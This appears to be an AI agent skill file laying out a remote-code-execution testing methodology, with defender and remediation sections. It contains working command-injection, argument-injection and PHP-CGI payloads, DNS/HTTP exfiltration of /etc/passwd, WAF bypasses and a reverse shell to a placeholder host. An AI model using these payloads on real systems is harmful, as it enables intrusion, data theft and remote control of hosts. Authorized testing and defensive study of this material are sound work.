---
name: godmode-rce
description: "Remote code / command execution for authorized web and API testing: detect and exploit OS command injection (in-band, blind, time-based), argument/option injection (CWE-88, including Windows Best-Fit 'WorstFit' and BatBadBut batch-file re-parsing), .NET SOAP client-proxy abuse (SOAPwn), and code injection in eval-family sinks (PHP, Python, Node, Ruby, Java, Perl). Covers input-to-shell discovery, separator/metacharacter payloads, blind confirmation via timing and OAST, filter/WAF bypass (quoting, variable expansion, IFS, wildcards, base64/encoding), argument-injection flag abuse when separators are filtered, deserialization and SSTI/SQLi→RCE chaining, and safe PoC handling. Load when user input may reach a shell, interpreter, or dangerous API — ping/host/convert/export features, file processors, webhooks, or when chaining another bug (SQLi/SSTI/SSRF/XXE/upload) to code execution."
version: "1.2.0"
last_verified: "2026-12-31"
category: web
surface: "Web application / API / Host OS"
severity: critical
difficulty: advanced
triggers:
  - "rce"
  - "remote code execution"
  - "command injection"
  - "os command injection"
  - "code injection"
  - "argument injection"
  - "eval injection"
  - "blind command injection"
  - "reverse shell"
  - "chain to rce"
  - "worstfit"
  - "batbadbut"
  - "soapwn"
tags:
  - injection
  - web
  - rce
  - owasp-top-10
mitre:
  - T1190
  - T1059
  - T1059.004
cwe:
  - CWE-78
  - CWE-77
  - CWE-88
  - CWE-94
owasp:
  - "A03:2021"
  - "A05:2025"
  - "WSTG-INPV-12"
capec:
  - CAPEC-248
  - CAPEC-88
tools:
  - burp-suite
  - interactsh
  - commix
  - sstimap
  - netcat
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-ssti
  - godmode-sqli
  - godmode-ssrf
  - godmode-xxe
  - godmode-waf-bypass
  - godmode-deserialization
  - godmode-nextjs-rsc
authorization: required
sources:
  - title: "PortSwigger Web Security Academy — OS command injection"
    url: "https://portswigger.net/web-security/os-command-injection"
    kind: docs
  - title: "OWASP WSTG — Testing for Command Injection (WSTG-INPV-12)"
    url: "https://owasp.org/www-project-web-security-testing-guide/stable/4-Web_Application_Security_Testing/07-Input_Validation_Testing/12-Testing_for_Command_Injection"
    kind: standard
  - title: "OWASP — Command Injection Defense Cheat Sheet"
    url: "https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html"
    kind: standard
  - title: "PayloadsAllTheThings — Command Injection"
    url: "https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection"
    kind: research
  - title: "PayloadsAllTheThings — Argument Injection"
    url: "https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Argument%20Injection"
    kind: research
  - title: "YesWeHack — The ultimate guide to OS command injection"
    url: "https://www.yeswehack.com/learn-bug-bounty/ultimate-guide-os-command-injection"
    date: "2024"
    kind: blog
  - title: "Fastly — Back to basics: OS command injection"
    url: "https://www.fastly.com/blog/back-to-basics-os-command-injection"
    kind: blog
  - title: "commix — automated command-injection exploitation tool"
    url: "https://github.com/commixproject/commix"
    kind: tool
  - title: "GTFOBins — Unix binaries for shell/command escape"
    url: "https://gtfobins.github.io/"
    kind: tool
  - title: "HackTricks — Command Injection"
    url: "https://book.hacktricks.xyz/pentesting-web/command-injection"
    kind: research
  - title: "DEVCORE — CVE-2024-4577: PHP-CGI argument injection RCE (Best-Fit encoding)"
    url: "https://devco.re/blog/2024/06/06/security-alert-cve-2024-4577-php-cgi-argument-injection-vulnerability-en/"
    date: "2024-06-06"
    kind: advisory
  - title: "NVD — CVE-2024-4577 (PHP-CGI argument injection)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2024-4577"
    date: "2024-06"
    kind: cve
  - title: "Sonar — argument-injection-vectors (curated exploitable-option list)"
    url: "https://sonarsource.github.io/argument-injection-vectors/"
    kind: research
  - title: "Sonar — Securing Developer Tools: Unpatched Code Vulnerabilities in Gogs (CVE-2024-39930/39932, argument injection)"
    url: "https://www.sonarsource.com/blog/securing-developer-tools-unpatched-code-vulnerabilities-in-gogs-1/"
    date: "2024-07"
    kind: research
  - title: "DEVCORE (Orange Tsai, Splitline) — WorstFit: Unveiling Hidden Transformers in Windows ANSI"
    url: "https://devco.re/blog/2025/01/09/worstfit-unveiling-hidden-transformers-in-windows-ansi/"
    date: "2025-01-09"
    kind: research
  - title: "Flatt Security (RyotaK) — BatBadBut: You can't securely execute commands on Windows"
    url: "https://flatt.tech/research/posts/batbadbut-you-cant-securely-execute-commands-on-windows/"
    date: "2024-04-09"
    kind: research
  - title: "watchTowr Labs (Piotr Bazydlo) — SOAPwn: Pwning .NET Framework Applications Through HTTP Client Proxies And WSDL"
    url: "https://labs.watchtowr.com/soapwn-pwning-net-framework-applications-through-http-client-proxies-and-wsdl/"
    date: "2025-12-10"
    kind: research
  - title: "Searchlight Cyber — JavaScript sandbox flaw (Goja) enabling RCE in Zendesk and Nuclei"
    url: "https://www.slcyber.io/blog/beacon-searchlight-researchers-uncover-javascript-sandbox-flaw-enabling-rce-in-zendesk-and-nuclei"
    date: "2026-09-10"
    kind: blog
  - title: "Trail of Bits — Prompt injection to RCE in AI agents (argument injection in allowlisted commands)"
    url: "https://blog.trailofbits.com/2025/10/22/prompt-injection-to-rce-in-ai-agents/"
    date: "2025-10-22"
    kind: research
  - title: "Metasploit module — php_cgi_arg_injection_rce_cve_2024_4577 (source)"
    url: "https://github.com/rapid7/metasploit-framework/blob/master/modules/exploits/windows/http/php_cgi_arg_injection_rce_cve_2024_4577.rb"
    date: "2024-06"
    kind: tool
  - title: "CVE record — CVE-2024-8926 (PHP-CGI Best-Fit fix bypass)"
    url: "https://www.cve.org/CVERecord?id=CVE-2024-8926"
    date: "2024-10-08"
    kind: cve
  - title: "CVE record — CVE-2025-44880 (Wavlink WL-WN579A3 adm.cgi command injection)"
    url: "https://www.cve.org/CVERecord?id=CVE-2025-44880"
    date: "2025-05-20"
    kind: cve
  - title: "vladko312 — Successful Errors: New Code Injection and SSTI Techniques (whitepaper v1.1)"
    url: "https://github.com/vladko312/Research_Successful_Errors"
    date: "2026-02-22"
    kind: research
  - title: "OWASP Top 10:2025 — A05 Injection"
    url: "https://owasp.org/Top10/2025/A05_2025-Injection/"
    date: "2025"
    kind: standard
---

# Remote Code / Command Execution — Offensive Testing Methodology

RCE is the top of the impact ladder: arbitrary commands or code on the server. It arrives two ways — **directly**, when user input reaches a shell (`system`/`exec`/backticks) or a dangerous interpreter sink (`eval`/`pickle`/`Function`), or **as a chain**, when another bug (SQLi, SSTI, SSRF→Redis, XXE, insecure upload, deserialization) is escalated to execution. Most modern RCE is **blind** — no command output in the response — so timing and OAST confirmation, plus filter bypass, are the core skills.

> **Authorization:** RCE is maximally sensitive. Only test inputs in a written, authorized scope. Confirm with benign commands (`id`, a DNS/HTTP callback, a timestamped canary file); treat reverse shells, persistence, and any host modification as destructive — get explicit approval, log every command, and clean up. Never run wipers/ransomware-style payloads. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Find input→exec sinks:** features that shell out (ping/traceroute/nslookup, DNS/host lookups, image/PDF convert, archive/zip, backup/export, git/SVN ops, "run"/"test" buttons) or interpreter sinks (template/formula eval, serialized objects, dynamic code).
2. **Confirm safely:** in-band separator test → if no output, **time-based** → if timing is unreliable, **OAST** (DNS/HTTP callback).
3. **Identify OS/shell** (Unix vs Windows; `sh`/`bash`/`cmd`/`powershell`) and the execution context (user, container).
4. **Beat filters:** separators, quoting, `$IFS`, variable expansion, wildcards, encoding; pivot to **argument injection** when separators are blocked.
5. **Escalate** only within scope: read a file, prove exec, then (if authorized) upgrade to an interactive shell.
6. **Prove impact safely** and report with parameterization/allowlist remediation.

---

## Reconnaissance & Surface Mapping

```text
# High-value "shells out" features
host/ping/traceroute/nslookup/whois tools        file convert (ImageMagick/ffmpeg/libreoffice)
PDF/thumbnail generation      backup/export/import     archive (zip/tar/unzip) with filenames
git/svn/package operations    "test connection" (sends host/cmd to a CLI)    cron/webhook runners
# Interpreter sinks (code injection, not shell)
eval()/exec() (PHP/Python/Ruby/Perl), Function()/vm (Node), Ognl/SpEL/EL (Java),
Marshal/pickle/unserialize/ObjectInputStream (deserialization -> see chaining)
# Newer sink families
AI / low-code: "validate/test this code" endpoints (Langflow CVE-2025-3248), workflow expression fields
  (n8n CVE-2025-68613), agent "safe command" allowlists (go test -exec, rg --pre, fd -x, git show --output)
Embedded JS sandboxes (Goja in Go apps, vm2-style) running user scripts or templates
.NET Framework apps that import a WSDL or let you set a SOAP endpoint URL (SOAPwn, see below)
Upload names spliced into a CLI wrapper: try a filename like  x;id;.png  (OAST variant preferred)
RSC / Next.js Server Function endpoints: CVE-2025-55182 is a deserialization RCE -> godmode-nextjs-rsc
```

Note the parameter and whether input is passed to a shell string (`sh -c "... $input"`) or to an exec array (`execve(cmd, [args])`) — the latter blocks separators but may allow **argument injection**.

---

## Detection & Triage

### In-band separator probe

```bash
# append a command with each separator; look for the extra output
; id            | id            || id           && id
`id`            $(id)          %0a id          # newline (URL-encoded)
# Windows
& whoami        | whoami        && whoami
```

Decision tree:

- Extra command **output appears in the response** → **in-band command injection**; enumerate.
- No output, but the **response time changes** with a sleep → **blind, time-based**.
- No output and no timing shift, but an **OAST callback fires** → **blind, OOB**.
- Only certain separators work → map the filter (which chars pass) before crafting.
- Input goes to an **exec array** (separators inert) → test **argument injection** (flags), not separators.
- Target is **Windows** and shells out (even via an array API) → test Best-Fit folding (WorstFit: fullwidth quote U+FF02, soft hyphen U+00AD, yen U+00A5) and `.bat`/`.cmd` re-parsing by `cmd.exe` (BatBadBut).
- Value is **stored and processed later** (becomes a filename, queue item, telemetry record) → second-order: use OAST and keep polling for an hour or more (CVE-2024-3400 fired from an hourly cron).
- **Eval/template sink but blind** → error-based or boolean-error probes (below) before slow timing.

### Time-based confirmation (blind)

```bash
# Unix
& sleep 10 &            ; sleep 10 ;            `sleep 10`            $(sleep 10)
| ping -c 10 127.0.0.1 |
# Windows
& ping -n 10 127.0.0.1 &
```

Repeat against a 0s baseline to rule out jitter. Caveat: if the app returns the HTTP response *before* the spawned command completes, timing won't register — use OAST instead.

### OAST confirmation (blind, most reliable)

```bash
# Unix — DNS beacon (works even when only DNS egress exists)
& nslookup <id>.oast.site &        ; curl http://<id>.oast.site ;
`nslookup $(whoami).<id>.oast.site`     # exfil whoami into the subdomain
# Windows
& nslookup <id>.oast.site &
```

A unique subdomain per payload attributes the callback to the exact field; embedding command output in the subdomain (`$(whoami).<id>...`) proves execution *and* leaks the result over DNS.

### Error-based / boolean-error code injection (blind eval sinks)

When an eval or template sink reflects nothing, make the injected expression raise an error whose message carries the result (error-based), or raise an error only when a condition is false (boolean-error). It is faster than timing and works across Python, PHP, Java EL/OGNL/SpEL, Ruby and Node. Cheap first probes: arithmetic that renders a computed value (`7*191` → `1337`), a divide-by-zero, and a valid/invalid expression pair compared for a status or body difference. The research ships universal detection payloads and per-language payloads for Python, PHP, Java, Ruby, NodeJS and Elixir; SSTImap (1.3.1+) automates the E (error-based) and B (boolean error-based blind) techniques. Source: vladko312, "Successful Errors: New Code Injection and SSTI Techniques", whitepaper v1.1 (https://github.com/vladko312/Research_Successful_Errors, 2026-02-22).

---

## Exploitation

### Enumerate (once execution is confirmed)

```bash
id; uname -a; hostname; whoami; pwd        # Unix context
cat /etc/passwd; ls -la /; env             # files + environment (secrets often in env)
# Windows
whoami; hostname; systeminfo; type C:\Windows\win.ini
```

### Blind output exfiltration

```bash
# over DNS (chunk/encode as needed)
& nslookup `whoami`.<id>.oast.site &
& for i in $(cat /etc/passwd | base64 -w0 | fold -w60); do nslookup $i.<id>.oast.site; done &
# over HTTP
& curl http://<id>.oast.site/?d=$(id | base64 -w0) &
# write output to a web-readable path you can then fetch
& id > /var/www/html/gm-<id>.txt &
```

### Code injection (interpreter sinks)

```php
// PHP eval context
system('id'); //      '.system('id').'      ${system('id')}
```
```python
# Python eval/exec context
__import__('os').system('id')
# os.popen read for output
__import__('os').popen('id').read()
```
```javascript
// Node Function/vm/eval context
require('child_process').execSync('id').toString()
global.process.mainModule.require('child_process').execSync('id')
```
```ruby
# Ruby
`id`    system('id')    eval("`id`")
```

For deserialization (pickle/unserialize/ObjectInputStream/Marshal) and SSTI code sinks, see the chaining section — those have their own primitives.

### Reverse / bind shell (gated — destructive, authorize first)

```bash
# Prefer upgrading only with approval. Examples (Unix):
bash -i >& /dev/tcp/<your-ip>/4444 0>&1
# mkfifo variant for restricted shells
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc <your-ip> 4444 >/tmp/f
# then upgrade TTY: python3 -c 'import pty;pty.spawn("/bin/bash")'
```

Use GTFOBins for turning allowed binaries into shells/file-read/privesc when the app runs a restricted command set.

---

## Argument / Option Injection (when separators are filtered)

If input is passed as an argument to a fixed binary (exec array; no shell), you can't add a new command — but you can inject **flags** that change the existing program's behaviour (CWE-88). This is the modern bypass when `;|&` are blocked and `escapeshellarg`-style quoting is in place.

```text
# generic: inputs starting with - / -- are treated as options
# curl: write/read arbitrary files, SSRF
-o /var/www/html/shell.php   --upload-file /etc/passwd   -K /path/to/config
# tar: run a program via checkpoint action
--checkpoint=1 --checkpoint-action=exec=sh\ shell.sh
# git: core.fsmonitor / ext:: / upload-pack to run commands
-c core.fsmonitor=id   ext::sh -c id
# wget: output to arbitrary path (filter-bypass style, cf. CVE-2024-0815)
-O /var/www/html/x.php
# zip/7z/rsync/find/ssh (-o ProxyCommand) all have exec-capable flags — see GTFOBins
ssh -o ProxyCommand='id;false' x@y
find . -exec id \;
```

Decision point: does the sink prepend `--` (end-of-options)? If not, a leading-dash value is interpreted as an option. Test with a harmless flag first (`--version`/`--help`) to confirm flag parsing before weaponizing.

**Windows-specific splitting.** Escaping by the caller does not survive two Windows behaviours:
- **WorstFit** (DEVCORE, 2025-01-09): ANSI entry points (`main()`, `GetCommandLineA`) "best-fit" characters missing from the code page. U+FF02 (fullwidth `＂`) becomes `"` on code pages 125x and 874, U+00AD becomes `-` on 932/936/950, U+00A5 becomes `\` on 932, U+20A9 becomes `\` on 949. Because PHP `escapeshellarg` or Python `subprocess` quoting runs before the conversion, an input like `＂ --use-askpass=calc ＂` (DEVCORE's wget example) splits into new arguments. Classes: filename smuggling, argument splitting, environment-variable confusion. CVEs: CVE-2024-4577 (PHP-CGI), CVE-2024-45720 (Subversion `svn.exe` <= 1.14.3).
- **BatBadBut** (Flatt Security, 2024-04-09): `CreateProcess` runs `.bat`/`.cmd` through `cmd.exe`, whose parsing differs from the runtime's escaping, so array exec is still injectable — e.g. Node `spawn('./test.bat', ['"&calc.exe'])`. Also hits extensionless commands that resolve to a batch file via `PATHEXT`. Status: Haskell, Node.js, PHP, Rust patched (Rust CVE-2024-24576, incomplete until 1.81.0 per CVE-2024-43402); Erlang, Go, Python, Ruby documented only; Java won't fix.
- **Java `Runtime.exec(String)`** tokenises on whitespace and ignores quotes; `${IFS}` in place of spaces keeps a payload one Java token that the downstream shell expands (ZDI's CVE-2025-20281 Cisco ISE write-up, 2025-07).

Payloads and code-page tables: [arsenal](arsenal.md) section 5b. In proofs, replace `calc` with a benign OAST `nslookup`.

### .NET SOAP client proxies and WSDL import (SOAPwn, 2025)

Piotr Bazydlo (watchTowr, 2025-12-10): `HttpWebClientProtocol` and its children (`SoapHttpClientProtocol`, `DiscoveryClientProtocol`, `HttpSimpleClientProtocol`, `HttpGetClientProtocol`, `HttpPostClientProtocol`) build the request with `WebRequest.Create`, which accepts `file://` and UNC URLs; the proxy then writes the SOAP request body to that path. Anyone who controls the proxy's `Url` controls the write target, and `ServiceDescriptionImporter` takes that URL from an attacker-supplied WSDL's `soap:address` without validation. Impact ladder: NTLM capture/relay via UNC, arbitrary file write (content is SOAP XML with some characters encoded), RCE via a web-shell or script drop. CVEs: CVE-2025-34392 (Barracuda Service Center RMM < 2025.1.1), CVE-2025-13659 (Ivanti EPM < 2024 SU4 SR1). Microsoft treats it as an application issue (documentation change only).

Recognise it: .NET Framework features that "add a web service", import a WSDL from a URL, or let an admin set a SOAP endpoint. Safe test: serve a benign WSDL whose `soap:address` points at an SMB/OAST listener you control and watch for the connection; only attempt a file write to a harmless, non-web path with written approval, then clean up. Related XML parsing issues: `godmode-xxe`; .NET formatter sinks reached the same way: `godmode-deserialization`.

### Embedded JavaScript sandboxes

Apps that run user JavaScript inside an embedded engine are code-injection sinks with an extra escape step. Searchlight Cyber (2026-09-10) reported a sandbox escape through Goja's TypedArray method implementation (Goja is a Go JS engine used by Zendesk, Nuclei, Grafana k6, PocketBase), demonstrated as RCE in Zendesk and Nuclei; both are patched and no CVE was named on the page. Fingerprint the engine and version, check its advisories, and treat "sandboxed" scripting features as in scope.

---

## Chaining Other Bugs to RCE

```text
SQLi      -> MSSQL xp_cmdshell / PostgreSQL COPY..TO PROGRAM / MySQL INTO OUTFILE webshell  (godmode-sqli)
SSTI      -> engine RCE gadget (Jinja2/Freemarker/Twig)                                     (godmode-ssti)
SSRF      -> gopher://Redis write webshell / internal unauth admin                          (godmode-ssrf)
XXE       -> php://expect, jar:, or file-write chains (parser/stack dependent)              (godmode-xxe)
Upload    -> drop .php/.jsp/.aspx webshell or poison a processed file (ImageMagick/ffmpeg)
Deserial. -> gadget chain (ysoserial Java, phpggc PHP, pickle Python) -> exec
```

Deserialization is often the highest-yield chain: identify the format (Java serialized `AC ED 00 05` / base64 `rO0`, PHP `O:`, Python pickle), then generate a gadget with `ysoserial`/`phpggc`. Gate execution behind approval.

---

## Current Techniques & Recent CVEs

Keep dated and sourced; verify numbers/versions against NVD or the vendor before reporting.

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| 2025-12 | **SOAPwn** — .NET `HttpWebClientProtocol` proxies accept `file://`/UNC URLs; WSDL `soap:address` sets the write target | .NET Framework apps importing WSDLs: CVE-2025-34392 Barracuda Service Center RMM < 2025.1.1, CVE-2025-13659 Ivanti EPM < 2024 SU4 SR1 | watchTowr (Bazydlo) 2025-12-10; section above |
| 2025-12 | **CVE-2025-68613 — n8n expression evaluator RCE** (authenticated) | n8n >= 0.211.0 < 1.120.4, and 1.121.0 (fixed 1.120.4 / 1.121.1 / 1.122.0) | workflow expression fields are eval sinks — CVE record |
| 2025-12 | **CVE-2025-55182 "React2Shell"** — pre-auth RCE via unsafe deserialization of RSC Flight payloads | `react-server-dom-webpack/-parcel/-turbopack` 19.0.0, 19.1.0, 19.1.1, 19.2.0 and frameworks on them (Next.js App Router) | a deserialization bug, not command injection: see `godmode-nextjs-rsc` and `godmode-deserialization` |
| 2025-11 | **CVE-2025-58034 — FortiWeb authenticated OS command injection** (CWE-78) | FortiWeb 8.0.0-8.0.1, 7.6.0-7.6.5, 7.4.0-7.4.10, 7.2.0-7.2.11, 7.0.0-7.0.11 | crafted HTTP requests or CLI — CVE record |
| 2025-06 | **CVE-2025-20281 — Cisco ISE / ISE-PIC pre-auth API injection → root** | ISE 3.3 and 3.4 (see Cisco advisory for patch levels) | ZDI's write-up uses `${IFS}` to survive Java `Runtime.exec(String)` tokenising — CVE record / ZDI |
| 2025-04 | **CVE-2025-3248 — Langflow unauth code injection** in `/api/v1/validate/code` | Langflow < 1.3.0 | "validated" Python `exec`: decorators and default-argument expressions run when the `def` executes (Horizon3.ai, 2025-04-09) — CVE record |
| 2025-01 | **WorstFit** — Windows Best-Fit folding as a general argument-splitting primitive | Windows ANSI-API programs: CVE-2024-45720 Subversion <= 1.14.3, plus Excel and Perforce cases per DEVCORE | DEVCORE 2025-01-09; section above |
| 2024-10 | **CVE-2024-8926 — fix bypass of CVE-2024-4577** on other code-page configurations | PHP 8.1 < 8.1.30, 8.2 < 8.2.24, 8.3 < 8.3.12 on Windows | hosts "patched" for CVE-2024-4577 can still be exposed — CVE record |
| 2024-06 | **CVE-2024-4577 — PHP-CGI argument injection → RCE** | PHP-CGI on **Windows**: 8.1 < 8.1.29, 8.2 < 8.2.20, 8.3 < 8.3.8; PHP <= 8.0 is EOL and unpatched. DEVCORE confirmed code execution on **Traditional Chinese (950), Simplified Chinese (936) and Japanese (932)** locales; other locales could not be fully ruled out. XAMPP for Windows is vulnerable by default via `/php-cgi/php-cgi.exe`; a plain `.php` URL works only if scripts run in CGI mode (Metasploit module notes) | Patch-bypass of CVE-2012-1823 via Windows **Best-Fit**: soft hyphen `%AD` is folded to `-`, injecting `-d allow_url_include=1 -d auto_prepend_file=php://input` → run POST-body PHP — DEVCORE (Orange Tsai) / CVE record |
| 2024-04 | **BatBadBut — batch-file argument escaping** | Windows; Rust < 1.77.2 (CVE-2024-24576), incomplete until 1.81.0 (CVE-2024-43402); other runtimes per Flatt's table | Flatt Security 2024-04-09; section above |
| 2024-04 | **CVE-2024-3400 — PAN-OS GlobalProtect file creation → command injection as root** | PAN-OS 10.2 < 10.2.9-h1, 11.0 < 11.0.4-h1, 11.1 < 11.1.2-h3 with GlobalProtect | second-order pattern: a traversal in the `SESSID` cookie creates a file whose *name* a cron job later passes to a shell (Rapid7 analysis); OAST fires up to an hour later |
| 2024-07 | **CVE-2024-39930 — Gogs built-in SSH server argument injection → RCE** | Gogs through 0.13.0, only with the built-in SSH server enabled; not Windows | authenticated; malicious `--split-string` env request in `internal/ssh/ssh.go` — Sonar / CVE record |
| 2024-07 | **CVE-2024-39932 — Gogs argument injection while previewing changes** | Gogs through 0.13.0 | Sonar / CVE record |
| 2025-05 | **CVE-2025-44880 — command injection in `/cgi-bin/adm.cgi`** | Wavlink WL-WN579A3 v1.0 (router) | CVE record does not state the auth requirement; low web-app value, kept as an embedded-CGI example |
| 2024-03 | **CVE-2024-0815 — command injection via download helper (filter bypass)** | PaddlePaddle `paddle.utils.download._wget_download` 2.6.0 | Filter on the URL/args bypassed to inject into `wget` — CVE record |
| 2025-10 | **CVE-2025-47901 — OS command injection** | Microchip Time Provider 4100 < 2.5 | authenticated web interface input reaches a shell — CVE record |
| ongoing | **Argument injection (CWE-88) as separator-filter bypass** | apps using exec arrays + `curl`/`git`/`tar`/`wget`/`rsync`/`ssh` | Inject `-`/`--` flags to repurpose the invoked binary — Sonar argument-injection-vectors / PayloadsAllTheThings / OWASP |
| ongoing | **`child_process` `shell:true` allowlist bypass** | Node.js apps that allowlist the command name but join args with `shell:true` | Shell metacharacters survive in the argument string → classic injection despite the allowlist — GHSA/Snyk |
| ongoing | **Deserialization → RCE gadget chains** | Java (ysoserial), PHP (phpggc), Python pickle | Primary modern RCE route in many stacks — `godmode-deserialization` |
| ongoing | **SSTI / SQLi / SSRF→Redis chains to RCE** | template engines, MSSQL/PgSQL, internal Redis | See the related godmode skills — PortSwigger / research |

Never invent CVE numbers; if unsure, cite the technique and the advisory.

---

## Payload Arsenal

The payloads above cover the common path. The **full, copy-paste arsenal** — all separator/metacharacter variants (Unix + Windows + PowerShell), blind time/OAST confirmations, per-language code-injection sinks (PHP, Python, Node, Ruby, Perl, Java EL/OGNL/SpEL), the **argument-injection flag catalogue** (`curl`/`wget`/`git`/`tar`/`rsync`/`ssh`/`zip`/`find`/`ffmpeg`/`gcc`/`java`), CVE-2024-4577-style PHP-CGI flag injection, GTFOBins escapes, and safe reverse-shell/upgrade snippets — is in [`arsenal.md`](arsenal.md) in this skill folder. Load it for the exhaustive per-sink set.

High-signal selection (separators, timing and OAST probes are in Detection above):

```bash
# argument injection when separators are filtered (value starts with -)
curl:  -o/var/www/html/s.php http://<id>/s   | tar: --checkpoint=1 --checkpoint-action=exec=id
git:   -c core.fsmonitor=id   | wget: -O/var/www/html/x.php http://<id>/x  | ssh: -oProxyCommand=id
# PHP-CGI Best-Fit flag injection (CVE-2024-4577, Windows) — query string
?%ADd+allow_url_include%3D1+%ADd+auto_prepend_file%3Dphp://input   (POST body = <?php system('whoami');?>)
```

## WAF / Filter / Defense Bypass

Each bypass is tied to the defense it defeats; the **full Bypass Playbook** — whitespace/`$IFS`, separator swaps, keyword splitting/quoting/globbing, base64/hex/env-var reconstruction, Windows `^`/substring, PowerShell encoding, and the argument-injection pivot with its flag catalogue — is in [`bypasses.md`](bypasses.md).

```bash
# blocked spaces -> ${IFS} / tab / brace expansion
cat${IFS}/etc/passwd        {cat,/etc/passwd}        cat$IFS$9/etc/passwd
# blocked separators -> newline / %0a, or background &
%0aid       %0a%0did
# keyword filters -> quoting / concatenation / globbing splits the word
c''at /etc/pas''swd         c\at /e\tc/pa\sswd        /???/c?t /etc/pa??wd   (wildcards)
w"h"o"a"mi                  $(printf 'id')            $(echo aWQ=|base64 -d)   (base64 the command)
# variable slicing (bash)
a=/etc/passwd; cat $a       ${PATH:0:1} -> "/"
# Windows: caret / quotes / env-var substring
who^ami       w"h"oami      %HOMEPATH:~0,1%
```

Match the bypass to the exact filter and shell observed. When separators are truly gone, switch to **argument injection** (above). Cross-surface WAF evasion lives in `godmode-waf-bypass`.

---

## Proving Impact (Safe PoC)

- Confirm with **`id`/`whoami`/`hostname`** or a **DNS/HTTP callback** — never a destructive command.
- Prove **arbitrary read** with a benign file (`/etc/hostname`, `/etc/passwd`, or a planted canary), not credentials/keys.
- Prove **write/exec** by creating a **timestamped canary** (`/tmp/gm-<id>-$(date +%s)`) rather than modifying app/system files.
- Capture: the request, the payload, the command output (or callback log), and the execution context (OS user/container). RCE = critical; this is enough for the report.
- Treat **reverse shells, persistence, lateral movement, and privilege escalation** as separate, explicitly-authorized phases — don't do them "to prove it."

## Detection / Defender View

- **In logs:** shell metacharacters (`;`, `|`, `&`, backticks, `$(`, `%0a`), `IFS`, leading `-`/`--` option values, `sleep`/`ping -c`, `nslookup`/`curl` to unfamiliar domains in request params; web/app process spawning `sh -c`, `cmd /c`, `powershell`, `nslookup`, `curl`, `nc`, `bash -i`.
- **Signatures/queries:** EDR on the web/app user spawning shells or network tools (highest-signal RCE detection); CRS command-injection rules; egress monitoring for DNS/HTTP beacons from app hosts; alert on new files in web roots (`*.php`/`*.jsp`/`*.aspx`).
- **Hunt:** unexpected child processes of the web server, outbound connections to raw IPs/ports (reverse shells), base64-decoded command patterns, argument-injection flags (`--checkpoint-action`, `-o ProxyCommand`, `core.fsmonitor`) in process args; deserialization markers (`rO0`, `AC ED 00 05`) in inputs.

## Remediation

- **Don't call the shell with user input.** Use parameterized/array exec APIs that pass args directly to the binary (`execve`-style: `subprocess.run([...], shell=False)`, `ProcessBuilder(list)`, `child_process.execFile`), never `system`/`sh -c "..."` with concatenation.
- **Prefer native libraries over shelling out** (e.g. a DNS library instead of invoking `nslookup`).
- **Allowlist** the exact operation/arguments; validate against a strict pattern; **prepend `--`** (end-of-options) to block argument injection, and reject values beginning with `-`.
- **Avoid dangerous interpreter sinks** (`eval`/`pickle`/`unserialize`/`ObjectInputStream`); if deserialization is required, use safe formats (JSON) or strict allowlists/look-ahead filters.
- **Least privilege + containment:** run the app as an unprivileged user, in a container/jail with no outbound egress and a read-only filesystem where possible, so even successful RCE is contained.
- **Windows:** use wide-character entry points and APIs (`wmain`, `_wgetenv`) or the system UTF-8 option to close Best-Fit splitting; call executables by full name with `.exe`, never pass user input to `.bat`/`.cmd`, and keep runtimes patched (Rust >= 1.81.0; Node.js April 2024 releases).
- **Agents and allowlists:** put `--` before user input, keep `shell=False`, sandbox the agent, and audit every allowlisted binary for exec-capable flags (GTFOBins / argument-injection-vectors).
- **Do not `exec` user code after an AST check** — decorators and defaults run at definition time; isolate in a separate process or sandbox instead.
- **.NET SOAP proxies:** never build proxies from untrusted WSDLs; allow only `http`/`https` in any proxy `Url` before the call.
- Patch stacks promptly and audit every "run a tool" feature.

## Engagement Cheatsheet

```bash
# 1. probe
; id    | id    && id    `id`    $(id)    %0aid         (Windows: & whoami &)
# 2. blind
time: & sleep 10 &      oast: & nslookup `whoami`.<id>.oast.site &
# 3. bypass filters
cat${IFS}/etc/passwd    {cat,/etc/passwd}    c''at /etc/pas''swd    $(echo aWQ=|base64 -d)
# 4. no separators? argument injection
curl -o /var/www/html/x.php ...     tar --checkpoint-action=exec=sh ...   (test --help first)
# 5. automate (commix 4.x; its DNS/ICMP exfil modules were removed, so use interactsh/Collaborator for OAST)
commix --url='https://target/?host=FUZZ' --level=2 --smart
sstimap -u 'https://target/?expr=*'          # eval/template sinks, error-based and boolean-error modes
# 6. prove with id/callback/canary, treat shells as a separate authorized phase, report param/allowlist fix
```

## Pitfalls & OPSEC

- Time-based tests false-positive on jittery networks and **fail entirely** if the app responds before the command finishes — cross-check with OAST.
- In-band output may be truncated/encoded by the app — if a command "does nothing," confirm via DNS/HTTP callback before dismissing.
- Exec-array sinks make separators inert; don't conclude "not vulnerable" without testing **argument injection**.
- Reverse shells, outbound connections, and new web-root files are **loud** and may trip EDR/IR — only with approval, and announce/clean up per ROE.
- Mind the OS/shell: `;`/`$IFS`/backticks are Unix; Windows wants `&`/`^`/`%VAR%` — a payload that fails may just be the wrong shell.
- Base64/encoded payloads need the right decoder present (`base64 -d` vs `-D` on macOS) and a shell to run them.
- Chained RCE (deserialization/SSTI/SQLi) often runs as a different/more-privileged service account — note the context; don't assume webserver user.

## Key References

- CWE-78 (OS command injection), CWE-77 (command injection), CWE-88 (argument injection), CWE-94 (code injection); OWASP A03:2021 / A05:2025; WSTG-INPV-12; CAPEC-248 / CAPEC-88; ATT&CK T1190, T1059 / T1059.004.
- PortSwigger Web Security Academy — OS command injection — https://portswigger.net/web-security/os-command-injection
- OWASP WSTG — Testing for Command Injection; OWASP Command Injection Defense Cheat Sheet — https://owasp.org
- PayloadsAllTheThings — Command Injection and Argument Injection — https://github.com/swisskyrepo/PayloadsAllTheThings
- commix — automated exploitation — https://github.com/commixproject/commix
- GTFOBins — binary-to-shell escapes — https://gtfobins.github.io/
